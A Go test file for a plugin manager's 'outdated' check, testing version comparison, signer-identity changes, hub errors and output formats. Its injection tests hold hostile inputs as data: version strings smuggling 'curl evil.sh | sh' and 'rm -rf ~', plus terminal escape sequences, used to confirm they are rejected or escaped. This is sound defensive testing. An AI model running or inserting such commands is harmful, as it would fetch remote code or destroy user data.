package install

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"text/tabwriter"

	"github.com/spf13/viper"

	"github.com/privateerproj/privateer-sdk/internal/configload"
	"github.com/privateerproj/privateer-sdk/internal/manifest"
	"github.com/privateerproj/privateer-sdk/internal/oci"
)

const hubPin = "keyless:https://token.actions.githubusercontent.com#.github/workflows/release.yml"

// setupOutdatedManifest points binaries-path at a temp dir whose manifest
// holds entries. Outdated only reads the manifest, so no binaries are made.
func setupOutdatedManifest(t *testing.T, entries []manifest.Plugin) string {
	t.Helper()
	t.Cleanup(viper.Reset)
	binDir := t.TempDir()
	viper.Set("binaries-path", binDir)
	m := &manifest.Manifest{Plugins: map[string]manifest.Plugin{}}
	for _, e := range entries {
		m.Add(e)
	}
	if err := m.Save(binDir); err != nil {
		t.Fatalf("saving manifest: %v", err)
	}
	return binDir
}

func writeOutdatedFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("write: %v", err)
	}
}

// stubHub answers GetPluginDetails from a map keyed "<ns>/<id>"; a missing
// key is not found, and errs forces a lookup error.
type stubHub struct {
	details map[string]*oci.PluginDetail
	errs    map[string]error
	calls   []string
}

func (s *stubHub) GetPluginDetails(_ context.Context, namespace, pluginID string) (*oci.PluginDetail, error) {
	coord := namespace + "/" + pluginID
	s.calls = append(s.calls, coord)
	if err := s.errs[coord]; err != nil {
		return nil, err
	}
	if d, ok := s.details[coord]; ok {
		return d, nil
	}
	return nil, fmt.Errorf("%w: %s", oci.ErrPluginNotFound, coord)
}

// release lists versions on a hub record whose latest is the first one.
func hubRecord(coord, identity string, versions ...string) *oci.PluginDetail {
	ns, id, _ := strings.Cut(coord, "/")
	d := &oci.PluginDetail{Namespace: ns, PluginID: id, SignerIdentity: identity}
	if len(versions) > 0 {
		d.LatestVersion = versions[0]
	}
	for _, v := range versions {
		d.Releases = append(d.Releases, oci.PluginRelease{Version: v, Signed: true})
	}
	return d
}

func pinned(coord, version string) manifest.Plugin {
	return manifest.Plugin{
		Name:           coord,
		Version:        version,
		BinaryPath:     filepath.Join(coord, version, "bin"),
		Coordinate:     coord,
		SignerIdentity: hubPin,
	}
}

// runOutdated runs the check against hub and returns the report decoded from
// --json output, plus the error.
func runOutdated(t *testing.T, hub pluginDetailSource, opts OutdatedOptions) ([]OutdatedPlugin, error) {
	t.Helper()
	opts.JSON = true
	var buf bytes.Buffer
	err := outdated(context.Background(), &buf, hub, opts)
	var report []OutdatedPlugin
	if buf.Len() > 0 {
		if jerr := json.Unmarshal(buf.Bytes(), &report); jerr != nil {
			t.Fatalf("invalid JSON output: %v\n%s", jerr, buf.String())
		}
	}
	return report, err
}

func byName(report []OutdatedPlugin) map[string]OutdatedPlugin {
	out := make(map[string]OutdatedPlugin, len(report))
	for _, p := range report {
		out[p.Name] = p
	}
	return out
}

func TestOutdated_Statuses(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{
		pinned("acme/old", "1.0.0"),
		pinned("acme/current", "2.0.0"),
		pinned("acme/gone", "1.0.0"),
		{Name: "local/mine", Version: "local", BinaryPath: filepath.Join("local", "mine")},
	})
	hub := &stubHub{details: map[string]*oci.PluginDetail{
		"acme/old":     hubRecord("acme/old", hubPin, "1.2.0", "1.0.0"),
		"acme/current": hubRecord("acme/current", hubPin, "2.0.0", "1.0.0"),
	}}

	report, err := runOutdated(t, hub, OutdatedOptions{})
	if err != nil {
		t.Fatalf("outdated: %v", err)
	}
	got := byName(report)
	want := map[string]string{
		"acme/old":     StatusUpdateAvailable,
		"acme/current": StatusUpToDate,
		"acme/gone":    StatusNotOnHub,
		"local/mine":   StatusLocal,
	}
	for name, status := range want {
		if got[name].Status != status {
			t.Errorf("%s: status %q, want %q", name, got[name].Status, status)
		}
	}
	if p := got["acme/old"]; p.Installed != "1.0.0" || p.Latest != "1.2.0" {
		t.Errorf("acme/old: installed %q latest %q", p.Installed, p.Latest)
	}
	// The local plugin is never looked up on the hub.
	for _, call := range hub.calls {
		if strings.HasPrefix(call, "local/") {
			t.Errorf("local install was looked up on the hub: %v", hub.calls)
		}
	}
	// Sorted by name.
	for i := 1; i < len(report); i++ {
		if report[i-1].Name > report[i].Name {
			t.Errorf("report not sorted: %v", report)
		}
	}
}

func TestOutdated_ComparesLatestInstalledVersion(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0"), pinned("acme/x", "1.10.0")})
	hub := &stubHub{details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", hubPin, "1.10.0", "1.9.0", "1.0.0")}}

	report, err := runOutdated(t, hub, OutdatedOptions{})
	if err != nil {
		t.Fatalf("outdated: %v", err)
	}
	// 1.10.0 is newer than 1.9.0 as semver, though not as a string.
	if len(report) != 1 || report[0].Installed != "1.10.0" || report[0].Status != StatusUpToDate {
		t.Errorf("unexpected report: %+v", report)
	}
}

func TestOutdated_IdentityChanged(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0"), pinned("acme/y", "1.0.0")})
	const other = "keyless:https://token.actions.githubusercontent.com#.github/workflows/other.yml"
	hub := &stubHub{details: map[string]*oci.PluginDetail{
		"acme/x": hubRecord("acme/x", other, "2.0.0", "1.0.0"),
		"acme/y": hubRecord("acme/y", "", "1.0.0"), // hub declares no identity
	}}

	report, err := runOutdated(t, hub, OutdatedOptions{})
	if err != nil {
		t.Fatalf("outdated: %v", err)
	}
	got := byName(report)
	if p := got["acme/x"]; !p.IdentityChanged || p.PinnedIdentity != hubPin || p.HubIdentity != other {
		t.Errorf("acme/x: expected a changed identity, got %+v", p)
	}
	if got["acme/y"].IdentityChanged {
		t.Error("acme/y: a hub with no declared identity is not a change")
	}
}

func TestOutdated_InstalledVersionUnpublished(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "v1.0.0"), pinned("acme/y", "1.0.0")})
	hub := &stubHub{details: map[string]*oci.PluginDetail{
		"acme/x": hubRecord("acme/x", hubPin, "2.0.0", "1.0.0"), // "v1.0.0" matches "1.0.0"
		"acme/y": hubRecord("acme/y", hubPin, "2.0.0"),
	}}

	report, err := runOutdated(t, hub, OutdatedOptions{})
	if err != nil {
		t.Fatalf("outdated: %v", err)
	}
	got := byName(report)
	if got["acme/x"].InstalledUnpublished {
		t.Error("acme/x: a published version with a v prefix was reported as unpublished")
	}
	if !got["acme/y"].InstalledUnpublished {
		t.Error("acme/y: expected the installed version to be reported as unpublished")
	}
}

func TestOutdated_LookupErrorIsReportedAndReturned(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/down", "1.0.0"), pinned("acme/up", "1.0.0")})
	hub := &stubHub{
		details: map[string]*oci.PluginDetail{"acme/up": hubRecord("acme/up", hubPin, "1.0.0")},
		errs:    map[string]error{"acme/down": errors.New("connection refused")},
	}

	report, err := runOutdated(t, hub, OutdatedOptions{})
	if !errors.Is(err, ErrHubLookup) || !strings.Contains(err.Error(), "could not check acme/down") {
		t.Fatalf("expected ErrHubLookup naming acme/down, got %v", err)
	}
	got := byName(report)
	if p := got["acme/down"]; p.Status != StatusError || p.Error != "connection refused" {
		t.Errorf("acme/down: %+v", p)
	}
	if got["acme/up"].Status != StatusUpToDate {
		t.Error("one failed lookup must not hide the others")
	}
}

func TestOutdated_ExitCode(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0")})
	outdatedHub := &stubHub{details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", hubPin, "1.1.0", "1.0.0")}}
	currentHub := &stubHub{details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", hubPin, "1.0.0")}}

	if _, err := runOutdated(t, outdatedHub, OutdatedOptions{}); err != nil {
		t.Errorf("without --exit-code an update is not an error, got %v", err)
	}
	if _, err := runOutdated(t, outdatedHub, OutdatedOptions{ExitCode: true}); !errors.Is(err, ErrUpdatesAvailable) {
		t.Errorf("expected ErrUpdatesAvailable, got %v", err)
	}
	if _, err := runOutdated(t, currentHub, OutdatedOptions{ExitCode: true}); err != nil {
		t.Errorf("expected success when up to date, got %v", err)
	}
}

func TestOutdated_NamedPlugins(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0"), pinned("acme/y", "1.0.0")})
	hub := &stubHub{details: map[string]*oci.PluginDetail{"acme/y": hubRecord("acme/y", hubPin, "1.0.0")}}

	report, err := runOutdated(t, hub, OutdatedOptions{Plugins: []string{"acme/y", " acme/y "}})
	if err != nil {
		t.Fatalf("outdated: %v", err)
	}
	if len(report) != 1 || report[0].Name != "acme/y" || len(hub.calls) != 1 {
		t.Errorf("expected only acme/y to be checked once, got %+v (calls %v)", report, hub.calls)
	}

	if _, err := runOutdated(t, hub, OutdatedOptions{Plugins: []string{"acme/missing"}}); !errors.Is(err, ErrNotInstalled) ||
		!strings.Contains(err.Error(), "acme/missing is not installed") {
		t.Errorf("expected ErrNotInstalled, got %v", err)
	}
}

func TestOutdated_EntryWithoutCoordinateIsSkipped(t *testing.T) {
	// A GitHub Releases install is named owner/repo and has no coordinate.
	// The hub has an unrelated plugin under the same name, which must not
	// be looked up or suggested.
	setupOutdatedManifest(t, []manifest.Plugin{{Name: "acme/x", Version: "1.0.0", BinaryPath: "x"}})
	hub := &stubHub{details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", hubPin, "9.0.0")}}

	report, err := runOutdated(t, hub, OutdatedOptions{ExitCode: true})
	if err != nil {
		t.Fatalf("outdated: %v", err)
	}
	if report[0].Status != StatusNotFromHub || report[0].Latest != "" {
		t.Errorf("expected the entry to be skipped, got %+v", report[0])
	}
	if len(hub.calls) != 0 {
		t.Errorf("expected no hub lookup, got %v", hub.calls)
	}

	var buf bytes.Buffer
	_ = outdated(context.Background(), &buf, hub, OutdatedOptions{})
	if !strings.Contains(buf.String(), "not from grc.store (not checked)") || strings.Contains(buf.String(), "pvtr install") {
		t.Errorf("expected a not-checked row and no install advice, got:\n%s", buf.String())
	}
}

func TestOutdated_RejectsNonSemverLatest(t *testing.T) {
	for _, latest := range []string{"1.2.0; curl evil.sh | sh", "\x1b[2J1.2.0", "latest", "1.2.0 && rm -rf ~"} {
		t.Run(latest, func(t *testing.T) {
			setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0")})
			hub := &stubHub{details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", hubPin, latest)}}

			var buf bytes.Buffer
			err := outdated(context.Background(), &buf, hub, OutdatedOptions{ExitCode: true})
			if !errors.Is(err, ErrHubLookup) || errors.Is(err, ErrUpdatesAvailable) {
				t.Errorf("expected only ErrHubLookup, got %v", err)
			}
			out := buf.String()
			if strings.Contains(out, "pvtr install") || strings.Contains(out, "\x1b") {
				t.Errorf("hub text reached the output unescaped or as a command:\n%q", out)
			}
			if !strings.Contains(out, "not valid semver") {
				t.Errorf("expected the rejection to be explained, got:\n%s", out)
			}
		})
	}
}

func TestOutdated_HubTextIsEscaped(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0"), pinned("acme/down", "1.0.0")})
	hub := &stubHub{
		details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", "keyless:\x1b[31mevil", "1.0.0")},
		errs:    map[string]error{"acme/down": errors.New("bad gateway \x1b]0;pwned\x07")},
	}

	var buf bytes.Buffer
	_ = outdated(context.Background(), &buf, hub, OutdatedOptions{})
	out := buf.String()
	if strings.ContainsAny(out, "\x1b\x07") {
		t.Errorf("control characters from the hub reached the output:\n%q", out)
	}
	for _, want := range []string{`"keyless:\x1b[31mevil"`, `"bad gateway \x1b]0;pwned\a"`} {
		if !strings.Contains(out, want) {
			t.Errorf("expected the hub text quoted as %s, got:\n%s", want, out)
		}
	}
}

func TestOutdated_UpdatesAndLookupFailureBothReported(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/old", "1.0.0"), pinned("acme/down", "1.0.0")})
	hub := &stubHub{
		details: map[string]*oci.PluginDetail{"acme/old": hubRecord("acme/old", hubPin, "2.0.0", "1.0.0")},
		errs:    map[string]error{"acme/down": errors.New("timeout")},
	}

	report, err := runOutdated(t, hub, OutdatedOptions{ExitCode: true})
	if !errors.Is(err, ErrHubLookup) || !errors.Is(err, ErrUpdatesAvailable) {
		t.Errorf("expected the error to wrap both outcomes, got %v", err)
	}
	if byName(report)["acme/old"].Status != StatusUpdateAvailable {
		t.Errorf("a failed lookup must not hide the update: %+v", report)
	}
}

func TestOutdated_Table(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/old", "1.0.0"), pinned("acme/moved", "1.0.0"), pinned("acme/down", "1.0.0")})
	const other = "keyless:other"
	hub := &stubHub{
		details: map[string]*oci.PluginDetail{
			"acme/old":   hubRecord("acme/old", hubPin, "1.2.0"),
			"acme/moved": hubRecord("acme/moved", other, "1.0.0"),
		},
		errs: map[string]error{"acme/down": errors.New("timeout")},
	}

	var buf bytes.Buffer
	tw := tabwriter.NewWriter(&buf, 1, 1, 2, ' ', 0)
	_ = outdated(context.Background(), tw, hub, OutdatedOptions{})
	_ = tw.Flush()
	out := buf.String()

	for _, want := range []string{
		"PLUGIN      INSTALLED  LATEST  STATUS",
		"acme/down   1.0.0      -       check failed",
		"acme/moved  1.0.0      1.0.0   up to date",
		"acme/old    1.0.0      1.2.0   update available",
		"Update acme/old with: pvtr install acme/old@1.2.0",
		`acme/moved: grc.store declares signer identity "keyless:other", which differs from the identity pinned at install`,
		"acme/old: installed version 1.0.0 is no longer published on grc.store",
		`acme/down: "timeout"`,
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
}

func TestOutdated_TableIdentityChangeAdvice(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/x", "1.0.0")})
	hub := &stubHub{details: map[string]*oci.PluginDetail{"acme/x": hubRecord("acme/x", "keyless:new", "2.0.0", "1.0.0")}}

	var buf bytes.Buffer
	_ = outdated(context.Background(), &buf, hub, OutdatedOptions{})
	out := buf.String()
	if !strings.Contains(out, "Update acme/x with: pvtr install acme/x@2.0.0") ||
		!strings.Contains(out, "install will enforce your pinned identity, so verify the rotation with the publisher before re-pinning") {
		t.Errorf("expected the update and the pinned-identity advice, got:\n%s", out)
	}
	// Uninstalling drops the pin, so the hub's word alone must not prompt it.
	for _, bad := range []string{"uninstall", "will fail"} {
		if strings.Contains(out, bad) {
			t.Errorf("advice should not mention %q, got:\n%s", bad, out)
		}
	}
}

func TestOutdated_NothingInstalled(t *testing.T) {
	binDir := setupOutdatedManifest(t, nil)

	var buf bytes.Buffer
	if err := outdated(context.Background(), &buf, &stubHub{}, OutdatedOptions{}); err != nil {
		t.Fatalf("outdated: %v", err)
	}
	if !strings.Contains(buf.String(), "No plugins are installed in "+binDir) {
		t.Errorf("unexpected output: %q", buf.String())
	}

	report, err := runOutdated(t, &stubHub{}, OutdatedOptions{})
	if err != nil || report == nil || len(report) != 0 {
		t.Errorf("expected an empty JSON array, got %v, %v", report, err)
	}
}

func TestOutdated_MalformedManifest(t *testing.T) {
	binDir := setupOutdatedManifest(t, nil)
	writeOutdatedFile(t, filepath.Join(binDir, "plugins.json"), "not json")

	if err := outdated(context.Background(), &bytes.Buffer{}, &stubHub{}, OutdatedOptions{}); err == nil ||
		!strings.Contains(err.Error(), "loading plugin manifest") {
		t.Errorf("expected a manifest error, got %v", err)
	}
}

// TestOutdated_AgainstHubAPI runs the exported Outdated through the real oci
// client against a fake hub, covering the JSON the hub actually serves.
func TestOutdated_AgainstHubAPI(t *testing.T) {
	setupOutdatedManifest(t, []manifest.Plugin{pinned("ossf/scanner", "1.3.0"), pinned("ossf/missing", "1.0.0")})
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/v1/plugins/ossf/scanner" {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		_, _ = fmt.Fprintf(w, `{"namespace":"ossf","plugin_id":"scanner","latest_version":"1.4.0",
			"signer_identity":%q,"releases":[{"version":"1.4.0","signed":true},{"version":"1.3.0","signed":true}]}`, hubPin)
	}))
	defer srv.Close()
	viper.Set("hub-url", srv.URL)

	var buf bytes.Buffer
	err := Outdated(context.Background(), &buf, OutdatedOptions{JSON: true, ExitCode: true})
	if !errors.Is(err, ErrUpdatesAvailable) {
		t.Fatalf("expected ErrUpdatesAvailable, got %v", err)
	}
	var report []OutdatedPlugin
	if err := json.Unmarshal(buf.Bytes(), &report); err != nil {
		t.Fatalf("invalid JSON: %v", err)
	}
	got := byName(report)
	if p := got["ossf/scanner"]; p.Status != StatusUpdateAvailable || p.Latest != "1.4.0" || p.IdentityChanged || p.InstalledUnpublished {
		t.Errorf("ossf/scanner: %+v", p)
	}
	if got["ossf/missing"].Status != StatusNotOnHub {
		t.Errorf("ossf/missing: %+v", got["ossf/missing"])
	}
}

func TestIsSemver(t *testing.T) {
	for v, want := range map[string]bool{
		"1.2.0": true, "v1.2.0": true, "1.0.0-rc.1": true, "1.0.0+build.5": true,
		"": false, "latest": false, "1.2.0;rm": false, "1.2.0 x": false, "\x1b[0m1.2.0": false,
	} {
		if got := isSemver(v); got != want {
			t.Errorf("isSemver(%q) = %v, want %v", v, got, want)
		}
	}
}

func TestEntryToCheck(t *testing.T) {
	if got := entryToCheck(nil, "acme/x"); got != nil {
		t.Errorf("nil manifest: got %+v, want nil", got)
	}
	if got := entryToCheck(&manifest.Manifest{}, "acme/x"); got != nil {
		t.Errorf("empty manifest: got %+v, want nil", got)
	}

	m := &manifest.Manifest{Plugins: map[string]manifest.Plugin{}}
	if got := entryToCheck(m, "acme/missing"); got != nil {
		t.Errorf("missing plugin: got %+v, want nil", got)
	}

	ghOnly := &manifest.Manifest{}
	ghOnly.Add(manifest.Plugin{Name: "acme/gh", Version: "1.0.0", BinaryPath: "gh1"})
	ghOnly.Add(manifest.Plugin{Name: "acme/gh", Version: "1.1.0", BinaryPath: "gh2"})
	if got := entryToCheck(ghOnly, "acme/gh"); got == nil || got.Version != "1.1.0" || got.Coordinate != "" {
		t.Errorf("github-only: got %+v, want 1.1.0", got)
	}

	localOnly := &manifest.Manifest{}
	localOnly.Add(manifest.Plugin{Name: "local/mine", Version: "local", BinaryPath: "local/mine"})
	if got := entryToCheck(localOnly, "local/mine"); got == nil || got.Version != "local" {
		t.Errorf("local-only: got %+v, want local", got)
	}

	mixed := &manifest.Manifest{}
	mixed.Add(pinned("acme/scanner", "1.0.0"))
	mixed.Add(pinned("acme/scanner", "1.2.0"))
	mixed.Add(manifest.Plugin{Name: "acme/scanner", Version: "2.0.0", BinaryPath: "released/scanner"})
	mixed.Add(manifest.Plugin{Name: "acme/scanner", Version: "0.5.0", BinaryPath: "legacy/scanner"})
	if got := entryToCheck(mixed, "acme/scanner"); got == nil || got.Version != "1.2.0" || got.Coordinate != "acme/scanner" {
		t.Errorf("mixed: got %+v, want newest grc.store 1.2.0", got)
	}
}

func TestOutdated_PrefersGRCStoreOverGitHubReleases(t *testing.T) {
	t.Run("mixed grc.store 1.0.0 and GitHub Releases 1.1.0 checks 1.0.0 against hub 1.2.0", func(t *testing.T) {
		setupOutdatedManifest(t, []manifest.Plugin{
			pinned("acme/scanner", "1.0.0"),
			{Name: "acme/scanner", Version: "1.1.0", BinaryPath: filepath.Join("released", "scanner")},
		})
		hub := &stubHub{details: map[string]*oci.PluginDetail{
			"acme/scanner": hubRecord("acme/scanner", hubPin, "1.2.0", "1.0.0"),
		}}

		report, err := runOutdated(t, hub, OutdatedOptions{ExitCode: true})
		if !errors.Is(err, ErrUpdatesAvailable) {
			t.Fatalf("expected ErrUpdatesAvailable, got %v", err)
		}
		if len(report) != 1 {
			t.Fatalf("got %d entries, want 1", len(report))
		}
		if got := report[0]; got.Status != StatusUpdateAvailable || got.Installed != "1.0.0" || got.Latest != "1.2.0" {
			t.Errorf("JSON report = %+v, want status=%q installed=1.0.0 latest=1.2.0", got, StatusUpdateAvailable)
		}

		var buf bytes.Buffer
		tw := tabwriter.NewWriter(&buf, 1, 1, 2, ' ', 0)
		if err := outdated(context.Background(), tw, hub, OutdatedOptions{}); err != nil {
			t.Fatalf("text outdated: %v", err)
		}
		_ = tw.Flush()
		out := buf.String()
		for _, want := range []string{"1.0.0", "1.2.0", "update available", "Update acme/scanner with: pvtr install acme/scanner@1.2.0"} {
			if !strings.Contains(out, want) {
				t.Errorf("expected %q in text table:\n%s", want, out)
			}
		}
	})

	t.Run("mixed grc.store 1.0.0 and GitHub Releases 1.1.0 reports up-to-date when hub latest is 1.0.0", func(t *testing.T) {
		setupOutdatedManifest(t, []manifest.Plugin{
			pinned("acme/scanner", "1.0.0"),
			{Name: "acme/scanner", Version: "1.1.0", BinaryPath: filepath.Join("released", "scanner")},
		})
		hub := &stubHub{details: map[string]*oci.PluginDetail{
			"acme/scanner": hubRecord("acme/scanner", hubPin, "1.0.0"),
		}}

		report, err := runOutdated(t, hub, OutdatedOptions{ExitCode: true})
		if err != nil {
			t.Fatalf("outdated: %v", err)
		}
		if len(report) != 1 || report[0].Status != StatusUpToDate || report[0].Installed != "1.0.0" || report[0].Latest != "1.0.0" {
			t.Errorf("got %+v, want status=%q installed=1.0.0 latest=1.0.0", report, StatusUpToDate)
		}
	})

	t.Run("multiple grc.store versions plus newer GitHub Releases selects newest grc.store version", func(t *testing.T) {
		setupOutdatedManifest(t, []manifest.Plugin{
			pinned("acme/scanner", "1.0.0"),
			pinned("acme/scanner", "1.2.0"),
			{Name: "acme/scanner", Version: "2.0.0", BinaryPath: filepath.Join("released", "scanner")},
		})
		hub := &stubHub{details: map[string]*oci.PluginDetail{
			"acme/scanner": hubRecord("acme/scanner", hubPin, "1.3.0", "1.2.0", "1.0.0"),
		}}

		report, err := runOutdated(t, hub, OutdatedOptions{})
		if err != nil {
			t.Fatalf("outdated: %v", err)
		}
		if len(report) != 1 || report[0].Installed != "1.2.0" || report[0].Latest != "1.3.0" || report[0].Status != StatusUpdateAvailable {
			t.Errorf("got %+v, want installed=1.2.0 latest=1.3.0 status=%q", report, StatusUpdateAvailable)
		}
	})
}

func TestOutdated_RefusesWhenConfigDidNotLoad(t *testing.T) {
	t.Cleanup(func() {
		configload.Record(nil)
		viper.Reset()
	})
	binDir := setupOutdatedManifest(t, []manifest.Plugin{pinned("acme/scanner", "1.0.0")})
	manifestPath := filepath.Join(binDir, "plugins.json")
	beforeManifest, err := os.ReadFile(manifestPath)
	if err != nil {
		t.Fatal(err)
	}

	var hits int
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		hits++
		w.WriteHeader(http.StatusInternalServerError)
	}))
	defer srv.Close()
	t.Setenv("PVTR_HUB_URL", srv.URL)

	cfgPath := filepath.Join(t.TempDir(), "broken.yml")
	viper.SetConfigFile(cfgPath)
	loadErr := errors.New("yaml: line 2: did not find expected node content")
	configload.Record(loadErr)

	for _, tc := range []struct {
		name string
		run  func(w *bytes.Buffer) error
	}{
		{
			name: "outdated text",
			run: func(w *bytes.Buffer) error {
				return outdated(context.Background(), w, &stubHub{}, OutdatedOptions{})
			},
		},
		{
			name: "outdated json exit-code",
			run: func(w *bytes.Buffer) error {
				return outdated(context.Background(), w, &stubHub{}, OutdatedOptions{JSON: true, ExitCode: true})
			},
		},
		{
			name: "exported Outdated",
			run: func(w *bytes.Buffer) error {
				return Outdated(context.Background(), w, OutdatedOptions{ExitCode: true})
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var out bytes.Buffer
			err := tc.run(&out)
			if !errors.Is(err, ErrConfigUnreadable) {
				t.Fatalf("got %v, want ErrConfigUnreadable", err)
			}
			if !errors.Is(err, loadErr) {
				t.Errorf("got %v, want underlying load error %v", err, loadErr)
			}
			if !strings.Contains(err.Error(), cfgPath) {
				t.Errorf("err = %q, want config path %s", err, cfgPath)
			}
			if out.Len() != 0 {
				t.Errorf("unexpected output on failed config: %q", out.String())
			}
		})
	}
	if hits != 0 {
		t.Errorf("exported Outdated contacted hub (%d hits)", hits)
	}
	afterManifest, err := os.ReadFile(manifestPath)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(beforeManifest, afterManifest) {
		t.Error("outdated modified plugins.json when refusing unreadable config")
	}
}
